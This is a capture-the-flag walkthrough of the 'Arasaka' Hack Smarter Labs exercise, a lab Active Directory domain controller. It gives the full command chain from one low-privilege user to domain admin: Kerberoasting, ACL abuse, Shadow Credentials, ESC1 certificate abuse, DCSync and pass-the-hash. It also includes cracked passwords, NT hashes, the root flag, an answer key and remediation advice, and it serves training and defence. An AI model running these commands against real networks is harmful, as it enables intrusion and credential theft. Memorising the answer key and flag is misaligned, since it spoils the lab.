# 🗼 Arasaka — Hack Smarter Labs

**A complete assumed-breach Active Directory walkthrough: from a single low-privilege credential to full domain compromise.**

[![Platform](https://img.shields.io/badge/Platform-Hack%20Smarter%20Labs-red?style=flat-square)](https://hacksmarter.io)
[![Difficulty](https://img.shields.io/badge/Difficulty-Easy-brightgreen?style=flat-square)]()
[![OS](https://img.shields.io/badge/OS-Windows%20Server%202022-blue?style=flat-square)]()
[![Category](https://img.shields.io/badge/Category-Active%20Directory-purple?style=flat-square)]()
[![AD CS](https://img.shields.io/badge/AD%20CS-ESC1-orange?style=flat-square)]()

> **Author:** Sharat S Unnithan  
> **Root Flag:** `fcf1dd0f08d1068a2f151fd2ec5ecf05`  
> **Source:** `C:\Users\Administrator\Desktop\root.txt`

---

## 📖 Overview

| Field | Value |
|---|---|
| **Target** | `10.0.21.178` |
| **Hostname** | `DC01.hacksmarter.local` |
| **Domain** | `HACKSMARTER.LOCAL` |
| **OS** | Windows Server 2022, Build 20348 |
| **Role** | Domain Controller + AD CS (Certificate Authority) |
| **CA Name** | `hacksmarter-DC01-CA` |
| **Scenario** | Assumed Breach |
| **Starting Credential** | `faraday:hacksmarter123` |
| **Lab Author** | Henry Lever |

> **Objective:** Simulate a realistic attack, escalating from a standard domain user (`faraday`) to Domain Administrator.

---

## 🧭 Attack Path at a Glance

```
┌──────────────────────────────────────────────────────────────────────────────┐
│                                                                              │
│   faraday (valid creds)                                                      │
│      │                                                                       │
│      ├──► Kerberoast alt.svc ──────────────► babygirl1                      │
│      │                                                                       │
│      ├──► alt.svc ──GenericAll──► Yorinobu                                  │
│      │         │                                                             │
│      │         └──► Password Reset ────────► Yorinobu:Pwned123!             │
│      │                                                                       │
│      ├──► Yorinobu ──GenericWrite──► Soulkiller.svc                         │
│      │         │                                                             │
│      │         └──► Shadow Credentials ───► NT hash                         │
│      │                                                                       │
│      ├──► Soulkiller.svc ──► ESC1 (AI_Takeover template)                    │
│      │         │                                                             │
│      │         └──► Certificate as Administrator                            │
│      │                                                                       │
│      ├──► PKINIT fails (KDC_ERR_KEY_EXPIRED)                                │
│      │         │                                                             │
│      │         └──► LDAP Schannel ────────► Add faraday to Domain Admins    │
│      │                                                                       │
│      ├──► DCSync ──────────────────────────► Administrator NT hash          │
│      │                                                                       │
│      └──► Pass-the-Hash (WinRM) ───────────► root.txt                       │
│                                                                              │
└──────────────────────────────────────────────────────────────────────────────┘
```

---

## 🛠️ Tooling

| Category | Tools |
|---|---|
| **Recon** | `nmap`, `dig`, `enum4linux`, `smbclient`, `ldapsearch`, `rpcdump.py` |
| **AD Enumeration** | `NetExec (nxc)`, `BloodHound`, `bloodhound-python` |
| **Kerberos** | `GetUserSPNs.py`, `hashcat` |
| **ACL Abuse** | `net rpc`, `certipy` |
| **AD CS** | `certipy-ad` |
| **Post-Exploitation** | `secretsdump.py`, `evil-winrm` |
| **Custom** | `bindtun1.so` (LD_PRELOAD VPN shim) |

---

## 🔍 Reconnaissance

### VPN Routing Fix

Initial ICMP failed — traffic routed through stale `tun0` instead of `tun1`. Resolved with an `LD_PRELOAD` shim binding to the correct interface:

```bash
gcc -shared -fPIC -O2 -o /tmp/bindtun1.so bindtun1.c -ldl
LD_PRELOAD=/tmp/bindtun1.so <tool> ...
```

### Port Scanning

> ⚠️ **Critical lesson:** High-rate `nmap` scans produce false "filtered" results on Windows due to RST rate limiting. Always re-scan slowly.

```bash
# Fast scan — missed AD ports
nmap -e tun1 -Pn -sT -p- --min-rate 1000 --max-retries 1 -T4 --open 10.0.21.178

# Slow re-scan — found Kerberos, LDAP, LDAPS, GC, WinRM
nmap -e tun1 -Pn -sT -p- --min-rate 300 --max-retries 2 -T3 --open 10.0.21.178
```

### Open Ports

```
53    DNS          88    Kerberos      135   RPC
139   NetBIOS      389   LDAP          445   SMB
464   kpasswd      593   RPC-HTTP      636   LDAPS
3268  GlobalCat    3269  GlobalCatSSL  3389  RDP
5985  WinRM        9389  ADWS          58084 AD CS (ICertPassage)
```

### Unauthenticated Enumeration — Dead Ends

| Service | Result |
|---|---|
| **DNS (53)** | Zone transfer refused; only DC in zone |
| **SMB (445)** | Null session setup OK, but `STATUS_ACCESS_DENIED` on shares |
| **LDAP (389)** | rootDSE readable; searches require bind |
| **RPC (135)** | Null lookups denied (`STATUS_ACCESS_DENIED`) |
| **AD CS (58084)** | `certsrv.exe` present; web enrollment disabled |
| **RDP (3389)** | NLA enabled; leaks host/domain via NTLM |
| **WinRM (5985)** | Enabled; post-exploitation target |

---

## 🔑 Initial Access — Kerberoasting

### Verify Starting Credential

```bash
nxc smb 10.0.21.178 -u faraday -p 'hacksmarter123'
# [+] hacksmarter.local\faraday:hacksmarter123
```

### Enumerate Users & Policy

```bash
nxc smb 10.0.21.178 -u faraday -p 'hacksmarter123' --shares --users --pass-pol
```

**Users:** `Administrator`, `Guest`, `krbtgt`, `Goro`, `alt.svc`, `Yorinobu`, `Hanako`, `Faraday`, `Smasher`, `Soulkiller.svc`, `Hellman`, `kei.svc`, `Silverhand.svc`, `Oda`, `the_emperor`

**Password Policy:**
- Minimum length: **5**
- Complexity: **Disabled**
- Lockout threshold: **None**

### Request TGS for SPN Accounts

```bash
GetUserSPNs.py 'hacksmarter.local/faraday:hacksmarter123' \
  -dc-ip 10.0.21.178 -request -outputfile evidence/kerberoast_hashes.txt
```

**Result:** `alt.svc` has SPN `AI/blackwall.hacksmarter.local`

### Crack the Ticket

```bash
hashcat -m 13100 evidence/kerberoast_hashes.txt \
  /usr/share/wordlists/rockyou.txt --force -O
```

**Cracked:** `alt.svc:babygirl1`

### Verify Access

```bash
nxc smb 10.0.21.178 -u alt.svc -p 'babygirl1'
# [+] hacksmarter.local\alt.svc:babygirl1

nxc rdp 10.0.21.178 -u alt.svc -p 'babygirl1'
# [+] RDP access confirmed
```

> `alt.svc` has RDP but **no WinRM** — next step is ACL abuse.

---

## 🕸️ ACL Abuse — GenericAll & GenericWrite

### BloodHound Collection

```bash
bloodhound-python -c All -d hacksmarter.local -u alt.svc -p 'babygirl1' \
  -dc DC01.hacksmarter.local -ns 10.0.21.178 --zip
```

**Key Relationships:**

```
YORINOBU        <── GenericAll   from ALT.SVC
SOULKILLER.SVC  <── GenericWrite from YORINOBU
```

### GenericAll → Reset Yorinobu's Password

```bash
net rpc password 'Yorinobu' 'Pwned123!' \
  -U 'hacksmarter.local/alt.svc%babygirl1' -S 10.0.21.178

nxc smb 10.0.21.178 -u Yorinobu -p 'Pwned123!'
# [+] hacksmarter.local\Yorinobu:Pwned123!
```

> ⚠️ **State Change:** Yorinobu's original password is unknown and cannot be restored. In a real engagement, coordinate this or use Shadow Credentials instead.

### GenericWrite → Shadow Credentials on Soulkiller.svc

```bash
certipy shadow auto -u 'Yorinobu@hacksmarter.local' -p 'Pwned123!' \
  -account 'Soulkiller.svc' -dc-ip 10.0.21.178 -target 10.0.21.178
```

**Result:**
```
[*] Successfully added Key Credential
[*] Got TGT
[*] NT hash for 'Soulkiller.svc': f4ab68f27303bcb4024650d8fc5f973a
[*] Restoring the old Key Credentials
[*] Successfully restored
```

---

## 🎫 AD CS Abuse — ESC1

### Enumerate AD CS

```bash
certipy find -u 'soulkiller.svc@hacksmarter.local' \
  -hashes ':f4ab68f27303bcb4024650d8fc5f973a' \
  -dc-ip 10.0.21.178 -target 10.0.21.178 -vulnerable -stdout
```

**Vulnerable Template:**

```
Template Name:              AI_Takeover
Client Authentication:      True
Enrollee Supplies Subject:  True
Requires Manager Approval:  False
Enrollment Rights:          HACKSMARTER.LOCAL\Soulkiller.svc
[!] Vulnerabilities:        ESC1
```

### Request Certificate as Administrator

```bash
certipy req -u 'soulkiller.svc@hacksmarter.local' \
  -hashes ':f4ab68f27303bcb4024650d8fc5f973a' \
  -ca 'hacksmarter-DC01-CA' -template 'AI_Takeover' \
  -upn 'administrator@hacksmarter.local' \
  -sid 'S-1-5-21-3154413470-3340737026-2748725799-500' \
  -dc-ip 10.0.21.178 -target 10.0.21.178 -out administrator_sid.pfx
```

> **Why SID matters:** Modern Windows uses strong certificate mapping. A UPN-only cert may be rejected; including the object SID ensures proper mapping.

### PKINIT Failure — KDC_ERR_KEY_EXPIRED

```bash
certipy auth -pfx administrator_sid.pfx -dc-ip 10.0.21.178 \
  -domain hacksmarter.local -username administrator
```

```
[-] Kerberos SessionError: KDC_ERR_KEY_EXPIRED
    (Password has expired; change password to reset)
```

> **Obstacle, not dead end.** The certificate still works for **LDAP Schannel** authentication.

### LDAP Schannel Authentication

```bash
certipy auth -pfx administrator_sid.pfx -dc-ip 10.0.21.178 \
  -domain hacksmarter.local -username administrator -ldap-shell
```

```
[*] Connecting to 'ldaps://10.0.21.178:636'
[*] Authenticated as: 'u:HACKSMARTER\Administrator'
```

---

## 👑 Domain Admin & DCSync

### Add faraday to Domain Admins

```bash
# In certipy LDAP shell:
add_user_to_group faraday "Domain Admins"
# Adding user: Faraday to group Domain Admins result: OK
```

**Verification:**

```bash
net rpc group members 'Domain Admins' \
  -U 'hacksmarter.local/faraday%hacksmarter123' -S 10.0.21.178

HACKSMARTER\Administrator
HACKSMARTER\Faraday
HACKSMARTER\the_emperor
```

### DCSync

```bash
secretsdump.py 'hacksmarter.local/faraday:hacksmarter123@10.0.21.178' \
  -just-dc -outputfile evidence/dcsync
```

**Administrator NT hash:**

```
4366ec0f86e29be2a4a5e87a1ba922ec
```

### Pass-the-Hash

```bash
nxc winrm 10.0.21.178 -u Administrator -H 4366ec0f86e29be2a4a5e87a1ba922ec
# [+] Pwn3d!

nxc smb 10.0.21.178 -u Administrator -H 4366ec0f86e29be2a4a5e87a1ba922ec --shares
# [+] Pwn3d! (ADMIN$, C$ READ/WRITE)
```

---

## 🚩 Flag Capture

```bash
nxc winrm 10.0.21.178 -u Administrator -H 4366ec0f86e29be2a4a5e87a1ba922ec \
  -x 'type C:\Users\Administrator\Desktop\root.txt'
```

```
fcf1dd0f08d1068a2f151fd2ec5ecf05
```

> No `user.txt` exists on this host — the lab is a single-DC domain compromise.

---

## 📋 Vulnerability Summary

| # | Vulnerability | Detail |
|---|---|---|
| 1 | **Kerberoastable service account** | `alt.svc` password in rockyou (`babygirl1`) |
| 2 | **GenericAll ACL** | `alt.svc` → `Yorinobu` (password reset) |
| 3 | **GenericWrite ACL** | `Yorinobu` → `Soulkiller.svc` (Shadow Credentials) |
| 4 | **AD CS ESC1** | `AI_Takeover` template allows enrollee-supplied subject |
| 5 | **Weak password policy** | 5-char minimum, no complexity, no lockout |
| 6 | **Null SMB authentication** | Anonymous session setup allowed |
| 7 | **WinRM enabled** | Clean remote shell post-compromise |
| 8 | **Expired Administrator password** | PKINIT blocked, but Schannel bypassed |

---

## 🚧 Dead Ends & Lessons Learned

### Dead Ends

| Attempt | Result |
|---|---|
| ICMP ping | Failed — wrong VPN route (`tun0` vs `tun1`) |
| Fast full TCP scan | Missed Kerberos/LDAP/WinRM due to RST rate limiting |
| Null SMB shares | Session OK, share enumeration denied |
| Anonymous LDAP search | Requires bind |
| RPC null session | `STATUS_ACCESS_DENIED` |
| `enum4linux` | No anonymous data |
| `kerbrute` | Hung — Go binary ignores `LD_PRELOAD` shim |
| Port 60889 | MS-FRS2 (DFS Replication), not exploitable |
| ESC8 (relay) | Web enrollment disabled |
| PKINIT as Administrator | `KDC_ERR_KEY_EXPIRED` |
| `user.txt` | Does not exist on this host |

### Key Lessons

1. **Check routing before declaring a host dead.** Multiple VPN profiles can misroute traffic.
2. **High-rate scans lie on Windows.** Re-check interesting ports slowly.
3. **AD attack paths are often ACL-based, not memory corruption.** BloodHound makes the graph obvious.
4. **Kerberoasting remains high-value.** One weak service password unlocks the chain.
5. **GenericAll = "become that user."** GenericWrite = Shadow Credentials.
6. **ESC1 is devastating** when low-priv principals can enroll and supply subject.
7. **SID in certificate matters** for modern strong mapping.
8. **A certificate is not only for PKINIT.** LDAP Schannel works when PKINIT fails.
9. **DCSync is the cleanest finish.** No code execution on the DC required.
10. **Cleanup matters.** Remove added group memberships; restore Shadow Credentials.

---

## 🧹 Cleanup & Remediation

### Cleanup Performed

| Action | Status |
|---|---|
| Remove `faraday` from Domain Admins | ✅ Done |
| Restore Shadow Credential on `Soulkiller.svc` | ✅ Certipy auto-restored |
| Yorinobu password reset | ⚠️ Irreversible — documented |

### Remediation Recommendations

| Finding | Fix |
|---|---|
| Kerberoastable `alt.svc` | Migrate to gMSA or 25+ char managed password |
| GenericAll/GenericWrite ACLs | Audit object ACLs; remove unnecessary rights |
| Shadow Credentials | Monitor `msDS-KeyCredentialLink` writes; require approval |
| ESC1 template | Disable "Enrollee Supplies Subject"; require manager approval |
| Weak password policy | Enforce 14+ chars, complexity, lockout |
| Null SMB auth | Disable anonymous session setup |
| Expired admin password | Enforce password rotation; monitor `KDC_ERR_KEY_EXPIRED` |

---

## 📂 Evidence Index

```
/home/shrdx/Arasaka/10.0.21.178/evidence/
├── ports_slow.txt              # Final port scan
├── kerberoast_hashes.txt       # TGS hash
├── kerberoast_cracked.txt      # babygirl1
├── bloodhound_*.zip            # AD collection
├── certipy_find.txt            # ESC1 discovery
├── administrator_sid.pfx       # Admin certificate
├── certipy_auth_admin_sid.txt  # PKINIT failure
├── dcsync.ntds                 # NTDS dump
├── root_flag.txt               # Flag capture
└── tools/bindtun1.so           # VPN shim
```

---

## 📜 Answer Key

| Item | Value |
|---|---|
| Starting credential | `faraday:hacksmarter123` |
| Kerberoastable account | `alt.svc` (SPN `AI/blackwall.hacksmarter.local`) |
| `alt.svc` password | `babygirl1` |
| ACL 1 | `alt.svc` GenericAll → `Yorinobu` |
| ACL 2 | `Yorinobu` GenericWrite → `Soulkiller.svc` |
| `Soulkiller.svc` NT hash | `f4ab68f27303bcb4024650d8fc5f973a` |
| Vulnerable AD CS template | `AI_Takeover` (ESC1) |
| CA name | `hacksmarter-DC01-CA` |
| Administrator NT hash | `4366ec0f86e29be2a4a5e87a1ba922ec` |
| Domain Admin proof | WinRM/SMB `Pwn3d!` with Administrator hash |
| **Root flag** | **`fcf1dd0f08d1068a2f151fd2ec5ecf05`** |
| User flag | None on this host |
| Flag source | `C:\Users\Administrator\Desktop\root.txt` |

---

## 🔗 More Walkthroughs

This walkthrough is also published on other platforms:

- **Medium:** [Arasaka — HackSmarter DC01: From a Low-Privilege Account to Full Active Directory Compromise](https://medium.com/@sharatsunnithan3/arasaka-hacksmarter-dc01-from-a-low-privilege-account-to-full-active-directory-compromise-5548063b32ac)
- **GitHub:** [SHARAT-S-UNNITHAN/Arasaka-Hack-Smarter-Labs](https://github.com/SHARAT-S-UNNITHAN/Arasaka-Hack-Smarter-Labs.git)

---

<p align="center">
  <i>Walkthrough by Sharat S Unnithan · Lab by Henry Lever · Hack Smarter Labs</i><br>
  <i>Happy hacking — and remember: clean up after yourself.</i>
</p>
